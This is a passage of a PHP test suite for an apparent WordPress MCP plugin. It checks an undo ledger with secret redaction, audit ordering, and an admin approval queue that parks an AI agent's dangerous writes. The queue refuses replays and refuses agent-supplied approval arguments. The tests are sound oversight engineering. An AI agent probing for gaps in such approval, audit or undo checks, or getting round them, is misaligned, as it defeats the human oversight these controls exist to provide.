		ok( ( '' !== $fn && function_exists( $fn ) ) xor isset( $reviewed[ $name ] ), $name . ': captures (' . $fn . ') or is on the reviewed list, not both' );
	}
	ok( $writes >= 80, 'catalog marks ' . $writes . ' write tools' );
	foreach ( array_keys( $reviewed ) as $name ) {
		ok( isset( $catalog[ $name ] ) && ! empty( $catalog[ $name ]['writes'] ), 'reviewed ' . $name . ' is a write tool in the catalog' );
	}
	// Reverse: every capture function the ledger defines is referenced by
	// the catalog (no dead capture a catalog edit could silently orphan),
	// except the documented internal helpers.
	$helpers = array( 'bt_mcp_capture_id', 'bt_mcp_capture_post_hint', 'bt_mcp_capture_post_state', 'bt_mcp_capture_term_target', 'bt_mcp_capture_ability' );
	$used    = array();
	foreach ( $catalog as $def ) {
		if ( ! empty( $def['capture'] ) ) {
			$used[ $def['capture'] ] = true;
		}
	}
	foreach ( get_defined_functions()['user'] as $fn ) {
		if ( 0 === strpos( $fn, 'bt_mcp_capture_' ) && ! in_array( $fn, $helpers, true ) ) {
			ok( isset( $used[ $fn ] ), $fn . ' is referenced by the catalog' );
		}
	}
	// The registry map and the catalog cover exactly the same tools, so a
	// catalog edit cannot no-op a capture or strand a handler.
	$catalog_keys = array_keys( $catalog );
	$map_keys     = array_keys( BT_MCP_Registry::handler_map() );
	sort( $catalog_keys );
	sort( $map_keys );
	eq( $map_keys, $catalog_keys, 'handler_map covers exactly the catalog tools' );
	eq( count( $catalog ), 179, 'catalog is 179 tools' );
	$dz = 0;
	foreach ( $catalog as $def ) {
		$dz += empty( $def['dangerous'] ) ? 0 : 1;
	}
	eq( $dz, 26, 'dangerous holds at 26' );
	foreach ( array( 'wp_get_approval', 'wp_get_undo' ) as $t ) {
		ok( empty( $catalog[ $t ]['dangerous'] ) && empty( $catalog[ $t ]['writes'] ), $t . ' is a read tool, not dangerous' );
		eq( $catalog[ $t ]['cap'], 'read', $t . ' needs only read' );
	}

	// Redaction.
	$n   = 0;
	$out = BT_MCP_Undo::redact(
		array(
			'password'     => 'p',
			'user_pass'    => '$P$Bhash',
			'nested'       => array( 'api_key' => 'k', 'license_key' => 'l', 'meta_key' => 'keep', 'secret-token' => 's' ),
			'hash'         => '$wp$2y$10$abc',
			'bcrypt'       => '$2y$10$abc',
			'argon'        => '$argon2id$v=19',
			'plain'        => 'hello',
			'key'          => 'keep-me',
			'auth_cookie'  => 'c',
			'obj'          => (object) array( 'session_tokens' => array( 'a' ) ),
		),
		$n
	);
	eq( $out['password'], '[REDACTED]', 'password key masked' );
	eq( $out['user_pass'], '[REDACTED]', 'user_pass key masked' );
	eq( $out['nested']['api_key'], '[REDACTED]', 'nested api_key masked' );
	eq( $out['nested']['license_key'], '[REDACTED]', '*_key masked' );
	eq( $out['nested']['meta_key'], 'keep', 'meta_key kept' );
	eq( $out['nested']['secret-token'], '[REDACTED]', 'secret-token masked' );
	eq( $out['hash'], '[REDACTED]', '$wp$ hash value masked' );
	eq( $out['bcrypt'], '[REDACTED]', 'bcrypt value masked' );
	eq( $out['argon'], '[REDACTED]', 'argon value masked' );
	eq( $out['plain'], 'hello', 'plain value kept' );
	eq( $out['key'], 'keep-me', 'bare key kept' );
	eq( $out['auth_cookie'], '[REDACTED]', 'auth_* masked' );
	eq( $out['obj']['session_tokens'], '[REDACTED]', 'object session_tokens masked' );
	eq( $n, 10, 'redaction count' );

	// User capture never holds the hash.
	$cap = BT_MCP_Undo::capture( 'wp_update_user', array( 'id' => 1 ) );
	ok( is_array( $cap ), 'user capture works' );
	ok( false === strpos( json_encode( $cap ), '$P$B' ), 'user capture has no password hash' );
	$cap = BT_MCP_Undo::capture( 'wp_delete_user', array( 'id' => 1 ) );
	ok( false === strpos( json_encode( $cap ), 'deadbeef' ) && false === strpos( json_encode( $cap ), '"CI"' ), 'delete capture drops session tokens and app passwords' );
	eq( $cap['hint']['tool'], 'wp_update_user', 'user capture hint names the restoring tool' );
	ok( null === BT_MCP_Undo::capture( 'wp_update_post', array( 'id' => 999999 ) ), 'missing target captures null' );
	eq( BT_MCP_Undo::capture( 'wp_get_site_settings', array() ), null, 'read tool captures null' );

	// Term capture resolves slugs like the handler.
	smart_add_term( 40, 'category', 'news', 3, array( 'color' => array( 'red' ) ) );
	$GLOBALS['term_objects'][ 40 ] = array( 5, 6, 7 );
	$by_id   = BT_MCP_Undo::capture( 'wp_delete_category', array( 'category_id' => 40 ) );
	$by_slug = BT_MCP_Undo::capture( 'wp_delete_category', array( 'slug' => 'news' ) );
	ok( is_array( $by_slug ), 'category delete by slug is captured' );
	eq( BT_MCP_Undo::state_sha( $by_slug['state'] ), BT_MCP_Undo::state_sha( $by_id['state'] ), 'slug and id capture the same state' );
	eq( $by_id['state']['object_ids'], array( 5, 6, 7 ), 'term capture records object ids' );
	smart_add_term( 41, 'category', '41', 2 );
	$by = BT_MCP_Undo::capture( 'wp_delete_category', array( 'id' => '41', 'by' => 'slug' ) );
	eq( $by ? (int) $by['state']['term']['term_id'] : 0, 41, 'by=slug captures the slug match, as the handler deletes it' );
	$m = BT_MCP_Undo::capture( 'wp_delete_term_meta', array( 'term_id' => 40, 'key' => 'color' ) );
	eq( $m['state']['rows'], array( 'red' ), 'term meta rows captured' );

	// Size caps -> L1; read-back mismatch refuses.
	$big = array( 'state' => array( 'x' => str_repeat( 'a', BT_MCP_Undo::ROW_MAX_BYTES + 1 ) ), 'hint' => array() );
	code( BT_MCP_Undo::store( 1, 'wp_update_user', array( 'id' => 2 ), $big ), 'bt_mcp_capture_too_large', 'row over 1 MB refused' );
	$GLOBALS['tables']['wp_bt_mcp_undo'][900] = array( 'id' => 900, 'bytes' => (string) ( BT_MCP_Undo::SITE_MAX_BYTES - 10 ), 'status' => 'captured', 'created_at' => gmdate( 'Y-m-d H:i:s' ), 'user_id' => '1', 'state' => '' );
	code( BT_MCP_Undo::store( 1, 'wp_update_user', array( 'id' => 2 ), array( 'state' => array( 'x' => 'abcdefghijklmnop' ), 'hint' => array() ) ), 'bt_mcp_capture_too_large', 'site cap of 50 MB refused' );
	unset( $GLOBALS['tables']['wp_bt_mcp_undo'][900] );
	$GLOBALS['table_mangle']['wp_bt_mcp_undo'] = 'state';
	code( BT_MCP_Undo::store( 1, 'wp_update_user', array( 'id' => 2 ), array( 'state' => array( 'x' => 1 ), 'hint' => array() ) ), 'bt_mcp_write_mismatch', 'ledger read-back mismatch refused' );
	$GLOBALS['table_mangle'] = array();
	$GLOBALS['table_insert_fail']['wp_bt_mcp_undo'] = true;
	code( BT_MCP_Undo::store( 1, 'wp_update_user', array( 'id' => 2 ), array( 'state' => array( 'x' => 1 ), 'hint' => array() ) ), 'bt_mcp_write_mismatch', 'ledger insert failure refused' );
	$GLOBALS['table_insert_fail'] = array();

	// Through the registry: mismatch refuses before the handler.
	smart_reset();
	$GLOBALS['table_mangle']['wp_bt_mcp_undo'] = 'state';
	$r = run( 'wp_update_user', array( 'id' => 2, 'first_name' => 'Zed' ) );
	code( $r, 'bt_mcp_write_mismatch', 'registry: ledger mismatch refuses the call' );
	ok( 'Zed' !== $GLOBALS['users'][2]->first_name, 'registry: handler never ran' );
	eq( last_audit()['result'], 'error', 'registry: attempt row closed as error' );
	$GLOBALS['table_mangle'] = array();

	// Oversized capture: Smart parks L1, YOLO runs with undo=none.
	smart_reset();
	$GLOBALS['user_meta'][2]['description'] = array( str_repeat( 'd', BT_MCP_Undo::ROW_MAX_BYTES + 5 ) );
	$r = run( 'wp_update_user', array( 'id' => 2, 'first_name' => 'Big' ) );
	code( $r, 'bt_mcp_approval_pending', 'Smart: capture too large parks' );
	eq( is_wp_error( $r ) ? $r->get_error_data()['rule'] : '', 'L1', 'Smart: parked under L1' );
	ok( 'Big' !== $GLOBALS['users'][2]->first_name, 'Smart: L1 park changed nothing' );
	eq( last_audit()['result'], 'parked', 'Smart: L1 attempt row closed as parked' );
	set_mode( 'safe' );
	$r = run( 'wp_update_user', array( 'id' => 2, 'first_name' => 'Big2' ) );
	ok( is_wp_error( $r ) && in_array( $r->get_error_data()['rule'], array( 'S0', 'L1' ), true ), 'Safe: parks (S0 before capture)' );
	set_mode( 'yolo' );
	$r = run( 'wp_update_user', array( 'id' => 2, 'first_name' => 'Big' ) );
	noerr( $r, 'YOLO: capture too large still runs' );
	ok( false !== strpos( last_audit()['detail'], 'undo=none:bt_mcp_capture_too_large' ), 'YOLO: audit notes undo=none' );

	// Ledger row: wp_get_undo, scoped to its owner.
	smart_reset();
	$GLOBALS['user_meta'][2]['first_name'] = array( 'Before' );
	$r = run( 'wp_update_user', array( 'id' => 2, 'first_name' => 'After' ) );
	noerr( $r, 'profile update runs in Smart' );
	ok( isset( $r['undo_id'] ) && $r['undo_id'] > 0, 'write result carries undo_id' );
	ok( isset( $r['previous'] ) && array_key_exists( 'first_name', $r['previous'] ), 'result carries previous for the changed field' );
	$u = run( 'wp_get_undo', array( 'id' => $r['undo_id'] ) );
	noerr( $u, 'wp_get_undo returns the row' );
	eq( $u['state']['fields']['first_name'], 'Before', 'ledger state holds the before value' );
	eq( $u['restore_hint']['tool'], 'wp_update_user', 'restore hint names the tool' );
	eq( $u['restore_hint']['args']['first_name'], 'Before', 'restore hint args restore the value' );
	$GLOBALS['user_id'] = 2;
	code( run( 'wp_get_undo', array( 'id' => $r['undo_id'] ) ), 'bt_mcp_undo_not_found', 'another user cannot read the row' );
	$GLOBALS['user_id'] = 1;
	code( run( 'wp_get_undo', array( 'id' => 0 ) ), 'bt_mcp_bad_args', 'id 0 refused' );
	ok( is_wp_error( run( 'wp_get_undo', array( 'id' => 'x' ) ) ), 'non-numeric id refused' );
	ok( is_wp_error( run( 'wp_get_undo', array( 'id' => 1.5 ) ) ), 'float id refused' );
	code( run( 'wp_get_undo', array( 'id' => 99999 ) ), 'bt_mcp_undo_not_found', 'unknown id not found' );
	code( run( 'wp_get_undo', array( 'id' => 1, 'all' => true ) ), 'bt_mcp_unsupported_arg', 'extra arg refused' );
	// Putting the hinted values back yields the captured state, byte for
	// byte (state_sha is stable). The real replay through the tools runs in
	// the Local proof (F3).
	$before = BT_MCP_Undo::state_sha( $u['state'] );
	$GLOBALS['user_meta'][2]['first_name'] = array( 'Drifted' );
	ok( BT_MCP_Undo::state_sha( BT_MCP_Undo::capture( 'wp_update_user', array( 'id' => 2 ) )['state'] ) !== $before, 'a changed target hashes differently' );
	$GLOBALS['user_meta'][2]['first_name'] = array( $u['restore_hint']['args']['first_name'] );
	$again = BT_MCP_Undo::capture( 'wp_update_user', array( 'id' => 2 ) );
	eq( BT_MCP_Undo::state_sha( $again['state'] ), $before, 'restoring the hinted value gives a byte-equal state' );
	ok( false === strpos( json_encode( $GLOBALS['tables'] ), '$P$B' ), 'no password hash anywhere in the ledger (F4)' );
}

/* ================================================================== */
/* 5. order                                                            */
/* ================================================================== */

function test_order() {
	smart_reset();
	$GLOBALS['seq'] = array();
	$r = run( 'wp_update_user', array( 'id' => 2, 'first_name' => 'Ord' ) );
	noerr( $r, 'ordered call runs' );
	$seq = array_values( array_filter( $GLOBALS['seq'], static function ( $s ) { return in_array( $s, array( 'insert:wp_bt_mcp_audit', 'insert:wp_bt_mcp_undo', 'handler:wp_update_user' ), true ); } ) );
	eq( $seq, array( 'insert:wp_bt_mcp_audit', 'insert:wp_bt_mcp_undo', 'handler:wp_update_user' ), 'audit begin, then capture, then handler' );
	$undo = undo_rows();
	eq( count( $undo ), 1, 'one ledger row' );
	eq( (int) $undo[0]['audit_id'], count( $GLOBALS['audit_rows'] ), 'ledger row points at the attempt row' );
	eq( $undo[0]['status'], 'linked', 'ledger row linked after the handler' );
	eq( last_audit()['result'], 'ok', 'attempt row closed ok' );
	eq( last_audit()['detail'], 'undo=' . $undo[0]['id'], 'audit detail carries undo id' );

	// Non-dangerous writes also open an attempt row first (D11).
	smart_reset();
	$GLOBALS['seq'] = array();
	$r = run( 'wp_update_user_meta', array( 'id' => 2, 'key' => 'karma', 'value' => 3 ) );
	noerr( $r, 'user meta write runs' );
	eq( $GLOBALS['seq'][0], 'insert:wp_bt_mcp_audit', 'non-dangerous write opens its audit row first' );

	// Reads do not open an attempt row or capture.
	smart_reset();
	$GLOBALS['seq'] = array();
	run( 'wp_get_site_settings' );
	eq( undo_rows(), array(), 'a read captures nothing' );
	eq( last_audit()['result'], 'ok', 'a read is logged after it runs' );

	// Audit insert failure refuses, in every mode.
	// (Safe parks this dangerous tool before any audit row; see test_queue.)
	foreach ( array( 'smart', 'yolo' ) as $mode ) {
		smart_reset();
		set_mode( $mode );
		$GLOBALS['audit_insert_fail'] = true;
		$r = run( 'wp_update_user_meta', array( 'id' => 2, 'key' => 'karma', 'value' => 9 ) );
		code( $r, 'bt_mcp_audit_unavailable', $mode . ': audit failure refuses' );
		eq( get_user_meta( 2, 'karma', true ), '', $mode . ': nothing written' );
		eq( undo_rows(), array(), $mode . ': nothing captured' );
	}

	// A crash leaves an open ledger row and a closed error audit row.
	smart_reset();
	$GLOBALS['throw_in_update_user'] = true;
	$r = run( 'wp_update_user', array( 'id' => 2, 'first_name' => 'Crash' ) );
	code( $r, 'bt_mcp_handler_exception', 'handler exception surfaces' );
	$undo = undo_rows();
	eq( count( $undo ), 1, 'crash: ledger row kept' );
	eq( $undo[0]['status'], 'captured', 'crash: ledger row left captured (not linked)' );
	ok( 0 === strpos( last_audit()['detail'], 'exception:' ), 'crash: audit row closed with the exception' );
}

/* ================================================================== */
/* 6. queue                                                            */
/* ================================================================== */

function park_password( $uid = 2, $pw = 'S3cret-plain-pw' ) {
	return run( 'wp_update_user', array( 'id' => $uid, 'password' => $pw ) );
}

function test_queue() {
	smart_reset();
	$r = park_password();
	code( $r, 'bt_mcp_approval_pending', '202 park code' );
	$d = $r->get_error_data();
	eq( $d['status'], 202, '202 status' );
	ok( (bool) preg_match( '/^[0-9a-f]{16}$/', $d['approval_id'] ), 'approval_id is 16 hex' );
	eq( $d['rule'], 'B1', 'rule in the park' );
	eq( $d['mode'], 'smart', 'mode in the park' );
	ok( (bool) preg_match( '/^\d{4}-\d\d-\d\dT\d\d:\d\d:\d\dZ$/', $d['expires_at'] ), 'expires_at ISO 8601 UTC' );
	ok( abs( strtotime( $d['expires_at'] ) - ( time() + 48 * 3600 ) ) < 5, 'expires in 48 h by default (D3)' );
	foreach ( array( 'Do not retry', 'Continue with other work', 'wp_get_approval' ) as $p ) {
		ok( false !== strpos( $r->get_error_message(), $p ), 'park message says: ' . $p );
	}
	$rows = pending_rows();
	eq( count( $rows ), 1, 'one queue row' );
	$row = $rows[0];
	eq( $row['status'], 'pending', 'row pending' );
	eq( $row['rule'], 'B1', 'row rule' );
	eq( (int) $row['user_id'], 1, 'row owner' );
	eq( $row['target'], 'id=2', 'row target summary' );
	ok( (bool) preg_match( '/^[0-9a-f]{64}$/', $row['before_sha'] ), 'before_sha recorded' );
	ok( false === strpos( $row['args_enc'], 'S3cret' ) && false === strpos( base64_decode( $row['args_enc'] ), 'S3cret' ), 'args encrypted at rest (F4)' );
	eq( BT_MCP_Queue::decrypt( $row['args_enc'] ), array( 'id' => 2, 'password' => 'S3cret-plain-pw' ), 'args decrypt' );
	ok( 'smart' === $row['mode'], 'row mode recorded' );
	eq( last_audit()['result'], 'parked', 'audit parked' );
	ok( false === strpos( json_encode( $GLOBALS['audit_rows'] ), 'S3cret' ), 'audit has no password' );

	// Dedupe and distinct rows.
	$r2 = park_password();
	eq( $r2->get_error_data()['approval_id'], $d['approval_id'], 'same call dedupes to the same row' );
	eq( count( pending_rows() ), 1, 'still one row' );
	$r3 = park_password( 2, 'other-pw' );
	ok( $r3->get_error_data()['approval_id'] !== $d['approval_id'], 'different args make a new row' );
	eq( BT_MCP_Queue::pending_count(), 2, 'pending_count 2' );

	// wp_get_approval: own rows only, read-only.
	$g = run( 'wp_get_approval', array( 'approval_id' => $d['approval_id'] ) );
	noerr( $g, 'wp_get_approval reads own row' );
	eq( $g['status'], 'pending', 'status pending' );
	eq( $g['rule'], 'B1', 'rule exposed' );
	ok( ! isset( $g['args_enc'] ) && ! isset( $g['token_hash'] ) && ! isset( $g['binding'] ), 'no args, token or binding exposed' );
	$g2 = run( 'wp_get_approval', array( 'approval_id' => strtoupper( $d['approval_id'] ) ) );
	noerr( $g2, 'uppercase id accepted' );
	$snapshot = $GLOBALS['tables']['wp_bt_mcp_pending'];
	$GLOBALS['user_id'] = 2;
	code( run( 'wp_get_approval', array( 'approval_id' => $d['approval_id'] ) ), 'bt_mcp_approval_not_found', 'another user gets not_found' );
	$GLOBALS['user_id'] = 1;
	code( run( 'wp_get_approval', array( 'approval_id' => 'zz' ) ), 'bt_mcp_bad_args', 'bad id refused' );
	code( run( 'wp_get_approval', array( 'approval_id' => 'ffffffffffffffff' ) ), 'bt_mcp_approval_not_found', 'unknown id' );
	code( run( 'wp_get_approval', array( 'approval_id' => '1234e56789012345' ) ), 'bt_mcp_approval_not_found', 'numeric-looking hex id is not refused as a bad object ID' );
	code( run( 'wp_get_approval', array( 'approval_id' => '1234567890123456' ) ), 'bt_mcp_approval_not_found', 'all-digit hex id reaches the handler' );
	code( run( 'wp_get_approval', array( 'approval_id' => $d['approval_id'], 'decision' => 'approve' ) ), 'bt_mcp_unsupported_arg', 'decision arg refused' );
	code( run( 'wp_get_approval', array( 'approval_id' => $d['approval_id'], 'status' => 'approved' ) ), 'bt_mcp_unsupported_arg', 'status arg refused' );
	eq( $GLOBALS['tables']['wp_bt_mcp_pending'], $snapshot, 'wp_get_approval changed no row (F5)' );

	// Reject.
	$GLOBALS['user_id'] = 2;
	code( BT_MCP_Queue::reject( $d['approval_id'] ), 'bt_mcp_admin_only', 'non-designated admin cannot reject (D4)' );
	code( BT_MCP_Queue::approve( $d['approval_id'] ), 'bt_mcp_admin_only', 'non-designated admin cannot approve (D4)' );
	$GLOBALS['user_id'] = 1;
	$GLOBALS['caps']['manage_options'] = false;
	code( BT_MCP_Queue::approve( $d['approval_id'] ), 'bt_mcp_admin_only', 'designated admin without manage_options cannot approve' );
	$GLOBALS['caps']['manage_options'] = true;
	eq( BT_MCP_Queue::reject( $d['approval_id'] ), true, 'admin rejects' );
	$row = BT_MCP_Queue::get( $d['approval_id'] );
	eq( $row['status'], 'rejected', 'row rejected' );
	eq( $row['args_enc'], '', 'rejected args wiped' );
	eq( (int) $row['decided_by'], 1, 'decided_by recorded' );
	code( BT_MCP_Queue::reject( $d['approval_id'] ), 'bt_mcp_approval_not_pending', 'reject twice refused' );
	code( BT_MCP_Queue::approve( $d['approval_id'] ), 'bt_mcp_approval_not_pending', 'approve after reject refused' );
	eq( $GLOBALS['users'][2]->user_pass, '$P$Bhash2', 'rejected password never applied' );
	eq( run( 'wp_get_approval', array( 'approval_id' => $d['approval_id'] ) )['status'], 'rejected', 'agent sees rejected' );

	// Approve executes as the original user, all gates on.
	$id3 = $r3->get_error_data()['approval_id'];
	$out = BT_MCP_Queue::approve( $id3 );
	eq( $out['status'], 'executed', 'approve executes' );
	eq( $GLOBALS['users'][2]->user_pass, '$P$Bchanged2', 'password applied on approve' );
	$row = BT_MCP_Queue::get( $id3 );
	eq( $row['status'], 'executed', 'row executed' );
	eq( $row['args_enc'], '', 'executed args wiped' );
	ok( (int) $row['result_audit_id'] > 0, 'result_audit_id recorded' );
	ok( (int) $row['undo_id'] > 0, 'undo_id recorded' );
	$g = run( 'wp_get_approval', array( 'approval_id' => $id3 ) );
	eq( $g['status'], 'executed', 'agent sees executed' );
	eq( $g['undo_id'], (int) $row['undo_id'], 'agent sees undo_id' );
	code( BT_MCP_Queue::approve( $id3 ), 'bt_mcp_approval_not_pending', 'executed row cannot run twice' );
	$approve_rows = array_values( array_filter( $GLOBALS['audit_rows'], static function ( $a ) { return 'bt-mcp/queue-approve' === $a['tool_name']; } ) );
	ok( in_array( 'ok', array_column( $approve_rows, 'result' ), true ), 'approve audited ok' );
	ok( in_array( 'error', array_column( $approve_rows, 'result' ), true ), 'second approve audited error' );
	ok( false === strpos( json_encode( $GLOBALS['tables'] ), 'other-pw' ), 'password gone from every table after execution (F4)' );

	// A1 approve: the delete runs; the deciding user is still current after.
	smart_reset();
	$p   = run( 'wp_delete_user', array( 'id' => 3, 'reassign' => 1 ) );
	$pid = $p->get_error_data()['approval_id'];
	ok( isset( $GLOBALS['users'][3] ), 'A1 parked: user 3 still there' );
	$out = BT_MCP_Queue::approve( $pid );
	eq( $out['status'], 'executed', 'A1 delete executes on approve' );
	ok( ! isset( $GLOBALS['users'][3] ), 'user 3 deleted' );
	eq( get_current_user_id(), 1, 'approver restored' );

	// Gates re-run on approve: cap removed -> failed; retry once; then closed.
	smart_reset();
	$p   = run( 'wp_delete_user', array( 'id' => 3, 'reassign' => 1 ) );
	$pid = $p->get_error_data()['approval_id'];
	$GLOBALS['caps']['delete_users'] = false;
	$out = BT_MCP_Queue::approve( $pid );
	eq( $out['status'], 'failed', 'gate 1 re-runs on approve: failed' );
	ok( false !== strpos( $out['result'], 'bt_mcp_forbidden' ), 'failure names the gate' );
	ok( isset( $GLOBALS['users'][3] ), 'nothing deleted' );
	ok( '' !== BT_MCP_Queue::get( $pid )['args_enc'], 'first failure keeps args for one retry' );
	$out = BT_MCP_Queue::approve( $pid );
	eq( $out['status'], 'failed', 'retry fails again' );
	eq( BT_MCP_Queue::get( $pid )['args_enc'], '', 'second failure wipes args' );
	code( BT_MCP_Queue::approve( $pid ), 'bt_mcp_approval_not_pending', 'no third attempt' );
	$GLOBALS['caps']['delete_users'] = true;

	// Rule changed between park and approve: refused.
	smart_reset();
	$GLOBALS['user_meta'][2]['description'] = array( str_repeat( 'd', BT_MCP_Undo::ROW_MAX_BYTES + 5 ) );
	$p   = run( 'wp_update_user', array( 'id' => 2, 'role' => 'author' ) );
	eq( $p->get_error_data()['rule'], 'L1', 'L1 park for the rule-change case' );
	$pid = $p->get_error_data()['approval_id'];
	$GLOBALS['users'][2]->roles = array( 'administrator' );
	$out = BT_MCP_Queue::approve( $pid, true );
	eq( $out['status'], 'failed', 'rule changed L1 -> B1: failed' );
	ok( false !== strpos( $out['result'], 'bt_mcp_approval_rule_changed' ), 'failure says rule changed' );
	eq( $GLOBALS['users'][2]->roles, array( 'administrator' ), 'role untouched' );

	// L1 approved: runs with undo=none.
	smart_reset();
	$GLOBALS['user_meta'][2]['description'] = array( str_repeat( 'd', BT_MCP_Undo::ROW_MAX_BYTES + 5 ) );
	$p   = run( 'wp_update_user', array( 'id' => 2, 'first_name' => 'Ell' ) );
	$out = BT_MCP_Queue::approve( $p->get_error_data()['approval_id'] );
	eq( $out['status'], 'executed', 'approved L1 executes' );
	eq( $GLOBALS['users'][2]->first_name, 'Ell', 'L1 change applied' );
	ok( false !== strpos( implode( ' ', array_column( $GLOBALS['audit_rows'], 'detail' ) ), 'undo=none:bt_mcp_capture_too_large' ), 'L1 execution audited undo=none' );

	// Stale: target changed since parking -> second confirm required (F8).
	smart_reset();
	$p   = park_password( 2, 'stale-pw' );
	$pid = $p->get_error_data()['approval_id'];
	$GLOBALS['user_meta'][2]['first_name'] = array( 'Changed at 8am' );
	code( BT_MCP_Queue::approve( $pid ), 'bt_mcp_approval_stale', 'stale row needs a second confirm' );
	eq( BT_MCP_Queue::get( $pid )['status'], 'stale', 'row marked stale' );
	eq( $GLOBALS['users'][2]->user_pass, '$P$Bhash2', 'stale approval did not execute' );
	code( BT_MCP_Queue::approve( $pid ), 'bt_mcp_approval_stale', 'still refused without confirm' );
	eq( run( 'wp_get_approval', array( 'approval_id' => $pid ) )['status'], 'stale', 'agent sees stale' );
	eq( BT_MCP_Queue::approve( $pid, true )['status'], 'executed', 'confirmed stale approval executes' );
	eq( $GLOBALS['users'][2]->user_pass, '$P$Bchanged2', 'password applied after confirm' );

	// Expiry.
	smart_reset();
	$p   = park_password( 2, 'exp-pw' );
	$pid = $p->get_error_data()['approval_id'];
	$GLOBALS['tables']['wp_bt_mcp_pending'][1]['expires_at'] = gmdate( 'Y-m-d H:i:s', time() - 60 );
	BT_MCP_Queue::sweep();
	$row = BT_MCP_Queue::get( $pid );
	eq( $row['status'], 'expired', 'past expiry -> expired' );
	eq( $row['args_enc'], '', 'expired args wiped' );
	code( BT_MCP_Queue::approve( $pid ), 'bt_mcp_approval_not_pending', 'expired cannot be approved' );
	eq( run( 'wp_get_approval', array( 'approval_id' => $pid ) )['status'], 'expired', 'agent sees expired' );
	$GLOBALS['tables']['wp_bt_mcp_pending'][1]['created_at'] = gmdate( 'Y-m-d H:i:s', time() - 31 * 86400 );
	BT_MCP_Queue::sweep();
	eq( BT_MCP_Queue::get( $pid ), null, 'rows older than 30 days pruned' );
	foreach ( array( 6 => 48, 11 => 48, 12 => 12, 72 => 72, 168 => 168, 169 => 48, 0 => 48 ) as $set => $want ) {
		update_option( 'bt_mcp_queue_expiry_hours', $set );
		eq( BT_MCP_Queue::expiry_hours(), $want, 'expiry option ' . $set . ' -> ' . $want );
	}
	update_option( 'bt_mcp_queue_expiry_hours', 72 );
	$p = park_password( 2, 'exp72' );
	ok( abs( strtotime( $p->get_error_data()['expires_at'] ) - ( time() + 72 * 3600 ) ) < 5, 'park uses the configured 72 h' );

	// Approved multi-step rows: windowed, claimed once, never replayable.
	smart_reset();
	$p   = park_password( 2, 'ms-pw' );
	$pid = $p->get_error_data()['approval_id'];
	$rid = (int) BT_MCP_Queue::get( $pid )['id'];
	$GLOBALS['tables']['wp_bt_mcp_pending'][ $rid ]['status']     = 'approved';
	$GLOBALS['tables']['wp_bt_mcp_pending'][ $rid ]['expires_at'] = gmdate( 'Y-m-d H:i:s', time() + 3600 );
	$args = array( 'id' => 2, 'password' => 'ms-pw' );
	eq( BT_MCP_Queue::approved_open( 'wp_update_user', $args, 'S0' ), null, 'approved_open: wrong rule claims nothing' );
	eq( BT_MCP_Queue::get( $pid )['status'], 'approved', 'approved_open: a rule mismatch leaves the row approved' );
	$claim = BT_MCP_Queue::approved_open( 'wp_update_user', $args, 'B1' );
	eq( is_array( $claim ) ? $claim['status'] : '', 'executing', 'approved_open claims the row (approved -> executing)' );
	eq( BT_MCP_Queue::approved_open( 'wp_update_user', $args, 'B1' ), null, 'approved_open: a claimed row cannot be claimed again' );
	BT_MCP_Queue::finish_open( $rid, 'approved', 'next step' );
	$row = BT_MCP_Queue::get( $pid );
	eq( $row['status'], 'approved', 'finish_open(approved) hands the row back for the next step' );
	ok( strtotime( $row['expires_at'] . ' UTC' ) <= time() + BT_MCP_Queue::APPROVED_HOURS * 3600 + 5, 'handed-back row has a bounded window' );
	ok( '' !== $row['args_enc'], 'handed-back row keeps its args for the next step' );
	// Through the registry: the approved row runs the identical call once.
	noerr( park_password( 2, 'ms-pw' ), 'approved row: the identical call runs once' );
	eq( $GLOBALS['users'][2]->user_pass, '$P$Bchanged2', 'approved row: change applied' );
	eq( BT_MCP_Queue::get( $pid )['status'] . '/' . BT_MCP_Queue::get( $pid )['args_enc'], 'executed/', 'approved row: executed and args wiped' );
	$GLOBALS['users'][2]->user_pass = '$P$Bhash2';
	code( park_password( 2, 'ms-pw' ), 'bt_mcp_approval_pending', 'approved row: a replay parks again, never runs' );
	eq( $GLOBALS['users'][2]->user_pass, '$P$Bhash2', 'approved row: replay changed nothing' );
	// An approved row past its window expires and cannot be claimed.
	smart_reset();
	$p   = park_password( 2, 'late-pw' );
	$pid = $p->get_error_data()['approval_id'];
	$rid = (int) BT_MCP_Queue::get( $pid )['id'];
	$GLOBALS['tables']['wp_bt_mcp_pending'][ $rid ]['status']     = 'approved';
	$GLOBALS['tables']['wp_bt_mcp_pending'][ $rid ]['expires_at'] = gmdate( 'Y-m-d H:i:s', time() - 60 );
	eq( BT_MCP_Queue::approved_open( 'wp_update_user', array( 'id' => 2, 'password' => 'late-pw' ), 'B1' ), null, 'approved row past its window is not claimed' );
	code( park_password( 2, 'late-pw' ), 'bt_mcp_approval_pending', 'approved row past its window: the call parks, never runs' );
	eq( $GLOBALS['users'][2]->user_pass, '$P$Bhash2', 'expired approval changed nothing' );
	BT_MCP_Queue::sweep();
	eq( BT_MCP_Queue::get( $pid )['status'] . '/' . BT_MCP_Queue::get( $pid )['args_enc'], 'expired/', 'sweep expires an approved row past its window, args wiped' );
	// A crash mid-run leaves the row executing; the sweep fails it, args wiped.
	smart_reset();
	$p   = park_password( 2, 'crash-pw' );
	$pid = $p->get_error_data()['approval_id'];
	$rid = (int) BT_MCP_Queue::get( $pid )['id'];
	$GLOBALS['tables']['wp_bt_mcp_pending'][ $rid ]['status']     = 'executing';
	$GLOBALS['tables']['wp_bt_mcp_pending'][ $rid ]['expires_at'] = gmdate( 'Y-m-d H:i:s', time() + 60 );
	BT_MCP_Queue::sweep();
	eq( BT_MCP_Queue::get( $pid )['status'], 'executing', 'executing row inside its window is left alone' );
	code( BT_MCP_Queue::approve( $pid ), 'bt_mcp_approval_not_pending', 'executing row cannot be approved again' );
	eq( BT_MCP_Queue::approved_open( 'wp_update_user', array( 'id' => 2, 'password' => 'crash-pw' ), 'B1' ), null, 'executing row cannot be claimed' );
	$GLOBALS['tables']['wp_bt_mcp_pending'][ $rid ]['expires_at'] = gmdate( 'Y-m-d H:i:s', time() - 60 );
	BT_MCP_Queue::sweep();
	$row = BT_MCP_Queue::get( $pid );
	eq( $row['status'] . '/' . $row['result'] . '/' . $row['args_enc'], 'failed/interrupted/', 'sweep fails an interrupted executing row, args wiped' );
	code( BT_MCP_Queue::approve( $pid ), 'bt_mcp_approval_not_pending', 'interrupted row cannot be re-approved (args gone)' );
	// Salt rotation.
	smart_reset();
	$p   = park_password( 2, 'salt-pw' );
	$pid = $p->get_error_data()['approval_id'];
	$GLOBALS['salt'] = 'rotated';
	code( BT_MCP_Queue::approve( $pid ), 'bt_mcp_key_rotated', 'rotated salt: key_rotated' );
